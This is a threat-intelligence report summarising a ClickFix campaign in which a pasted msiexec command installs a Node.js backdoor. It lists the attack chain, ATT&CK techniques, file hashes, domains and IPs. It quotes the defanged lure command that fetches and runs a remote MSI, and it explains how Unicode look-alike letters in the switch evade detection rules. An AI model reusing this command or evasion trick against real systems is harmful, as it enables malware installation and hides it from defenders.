---
id: 2026-12-clickfix-nodejs
title: ClickFix lure uses Unicode msiexec switches to install a Node.js backdoor
source: Palo Alto Networks Unit 42
source_url: https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2026-12-18-ClickFix-pushes-malicious-MSI-for-Node_js-backdoor.txt
references:
  - https://x.com/Unit42_Intel/status/2134007046160662579
reliability: B
published: 2026-12-18
observed: 2026-12-09
tlp: CLEAR
attack:
  - {id: T1204.004, name: Malicious Copy and Paste}
  - {id: T1218.007, name: Msiexec}
  - {id: T1027.010, name: Command Obfuscation}
  - {id: T1059.005, name: Visual Basic}
  - {id: T1059.007, name: JavaScript}
  - {id: T1547.001, name: Registry Run Keys / Startup Folder}
  - {id: T1071.001, name: Web Protocols}
---

# Summary

Analyst's summary of the Unit 42 post linked above. The facts are theirs, the wording is ours.

In December 2026 a compromised website loaded a ClickFix script that told the visitor to
paste a command into the Windows Run dialog. The command installs an MSI from a remote
server. The MSI unpacks its own Node.js runtime and starts a backdoor, a newer build of the
Azure30 malware that ThreatHunter.ai and Blackpoint Cyber described in October. One
organisation was fully compromised. A second saw the same command syntax.

# Attack chain

1. The browser loads the lure script from keywordstatic[.]com.
2. The user pastes the command into Win+R, so explorer.exe starts it:
   `msiexec.exe -Q /paᶜKᵃGe "hxxp[:]//fitrecorscs[.]help/ms-calidion"`
   Two letters of the package switch are Unicode modifier letters (U+1D9C and U+1D43).
   Windows still accepts the switch, but a rule looking for the text "/package" does not match.
3. msiexec.exe writes node.exe, TanSlate.js, HostRuntime89.vbs and several .pak files below
   %LOCALAPPDATA%\IndigoSepia\, then runs `wscript.exe //B //Nologo HostRuntime89.vbs`.
4. The bundled %LOCALAPPDATA%\IndigoSepia\runtime\node.exe runs TanSlate.js, which writes
   archives named %TEMP%\wra-unpack-*.tar and starts tar.exe three times to unpack them.
5. A second script, OliveTopazDusk.js, starts the persistent node.exe process. It talks to
   fltrecorscs[.]help in clear-text HTTP on port 443.
6. About two minutes after launch, reg.exe adds a value named IndigoSepia to the user's
   CurrentVersion\Run key. The value runs `wscript.exe //B //Nologo` on the .vbs launcher in
   %LOCALAPPDATA%.

The delivery domain and the C2 domain differ by a single letter: fitrecorscs[.]help delivers
the MSI and fltrecorscs[.]help is the C2.

# Indicators

## File hashes (SHA-256)

- 02b2d470e1bd063d57603501d393c77ea8c5a4d3d68c974a13181d84798e3d1c - ms-calidion.msi, the installer
- 077fa18cc808a5e96b2e0e4e0632b99048c8881ca2bc2e4c8ab7f47952154001 - TanSlate.js, the unpacker
- 4579c1a6d7edca7701bfa562d3b6184d76bf0a3ed1a9e981cd4320f83c24480c - HostRuntime89.vbs, the launcher

## Malicious domains and URLs

- fitrecorscs[.]help - MSI delivery
- hxxp[:]//fitrecorscs[.]help/ms-calidion - MSI delivery
- fltrecorscs[.]help - C2
- hxxp[:]//fltrecorscs[.]help:443/api/agent/script - C2, clear-text HTTP on port 443
- oconlrol[.]help - related delivery domain on the same server
- farecosdc[.]help - related ClickFix domain, payload not recovered
- hxxp[:]//farecosdc[.]help/ms-conditions - related ClickFix URL, payload not recovered
- keywordstatic[.]com - lure script host
- hxxps[:]//keywordstatic[.]com/semantic.js - lure script

## Malicious IP addresses

- 96.62.217[.]74 - C2, hosts fltrecorscs[.]help
- 96.62.217[.]75 - delivery, hosts fitrecorscs[.]help and oconlrol[.]help
